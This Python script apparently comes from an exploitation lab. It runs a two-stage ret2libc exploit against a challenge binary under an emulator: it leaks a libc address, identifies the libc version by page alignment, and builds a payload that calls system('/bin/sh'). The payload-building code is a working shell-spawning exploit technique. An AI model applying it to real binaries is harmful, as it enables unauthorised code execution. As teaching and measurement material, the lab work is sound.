#!/usr/bin/env python3
"""Experiment: identify the target libc from a leak, and show what happens when
a payload is built for the wrong libc.

A ret2libc payload needs ``system`` / ``"/bin/sh"`` offsets that match the libc
actually mapped in the target.  ASLR randomises the load base but not the page
offset of a symbol, so for a leaked address ``L`` and candidate offset ``O`` the
derived base ``B = L - O`` must be page aligned; normally exactly one candidate
satisfies that.

The experiment
  1. runs ret2libc3's first stage under Qiling and captures ``L``;
  2. scores every libc in bin/libc_db.json (2.23/2.27/2.31);
  3. rebuilds stage 2 with each candidate and runs it.  The pivot hook is
     installed only on the *real* system() address, so "did the intended
     system() get called?" is measured honestly.
"""
from __future__ import annotations

import json
import sys
from pathlib import Path

LAB_ROOT = Path(__file__).absolute().parents[2]
sys.path.insert(0, str(LAB_ROOT / "src"))
sys.path.insert(0, str(LAB_ROOT / "src" / "basic"))

from common import targets  # noqa: E402
from verify.emu import Emu  # noqa: E402

DB_ALL = json.loads((LAB_ROOT / "bin" / "libc_db.json").read_text(encoding="utf-8"))
# the ret2libc3 experiment is 32-bit only; ignore the amd64 entry
DB = {k: v for k, v in DB_ALL.items() if "amd64" not in k}
OUT = LAB_ROOT / "evidence" / "transcripts" / "libc_matching.txt"
T = targets.CHALLENGES["ret2libc3"]


def stage1() -> bytes:
    from pwn import flat, p32

    return flat(b"A" * T["offset"], p32(T["puts_plt"]), p32(T["main"]),
                p32(T["libc_start_main_got"]))


def stage2(leak: int, version: str) -> bytes:
    from pwn import flat, p32

    info = DB[version]
    base = leak - info["__libc_start_main"]
    return flat(b"A" * T["offset_stage2"], p32(base + info["system"]), p32(0),
                p32(base + info["bin_sh"]))


def match(leak: int) -> list[dict]:
    rows = []
    for version, info in DB.items():
        base = leak - info["__libc_start_main"]
        rows.append({
            "version": version,
            "offset": info["__libc_start_main"],
            "base": base,
            "aligned": base % 0x1000 == 0,
            "system": base + info["system"],
        })
    return rows


def run_case(leak: int, version: str) -> Emu:
    emu = Emu("ret2libc3", echo=False)

    def setup(ql):
        # always hook the real (bundled 2.23) system address
        emu.pivot_system(emu.libc_base() + DB["2.23"]["system"])

    emu.ql.hook_address(setup, T["main"])
    emu.feed(stage1() + b"\n", stage2(leak, version) + b"\n",
             b"echo PWNED_libc_%s; exit\n" % version.encode())
    emu.run()
    return emu


def main() -> int:
    OUT.parent.mkdir(parents=True, exist_ok=True)
    lines = ["== libc version matching experiment ==", ""]

    probe = Emu("ret2libc3", echo=False)
    probe.feed(stage1() + b"\n")
    probe.run()
    import ret2libc3 as libc3

    leak = libc3.parse_leak(probe.out.raw())
    lines.append(f"leaked __libc_start_main = {leak:#x}")
    lines.append("")

    rows = match(leak)
    lines.append(f"{'libc':6s} {'offset':>10s} {'derived base':>14s} "
                 f"{'page-aligned':>13s} {'would-call':>11s}")
    for r in rows:
        lines.append(f"{r['version']:6s} {r['offset']:#10x} {r['base']:#14x} "
                     f"{str(r['aligned']):>13s} {r['system']:#11x}")
    winners = [r["version"] for r in rows if r["aligned"]]
    lines.append("")
    lines.append(f"page-aligned candidates: {winners}")
    lines.append("")

    results = {}
    for version in DB:
        emu = run_case(leak, version)
        intended = any(e[0] == "system" and e[1] == "/bin/sh" for e in emu.events)
        accidental = b"$ " in emu.out.raw() or b"PWNED_libc_" in emu.out.raw()
        results[version] = intended
        lines.append(f"[{version}] intended system('/bin/sh') reached = {intended}; "
                     f"shell-output-seen = {accidental}; errors = {emu.errors}")
        tail = [ln.encode("ascii", "replace").decode() for ln in emu.text.splitlines()[-3:]]
        lines.append("        tail: " + " | ".join(tail))

    lines.append("")
    ok = results.get("2.23", False) and not results.get("2.27", True) and not results.get("2.31", True)
    lines.append("conclusion: only 2.23 derives a page-aligned base and reaches the "
                 "intended system(); wrong candidates land on unrelated code "
                 "(any shell seen there is an unreliable accident).")
    lines.append("EXPERIMENT " + ("PASS" if ok else "FAIL"))

    text = "\n".join(lines)
    OUT.write_text(text + "\n", encoding="utf-8")
    print(text)
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
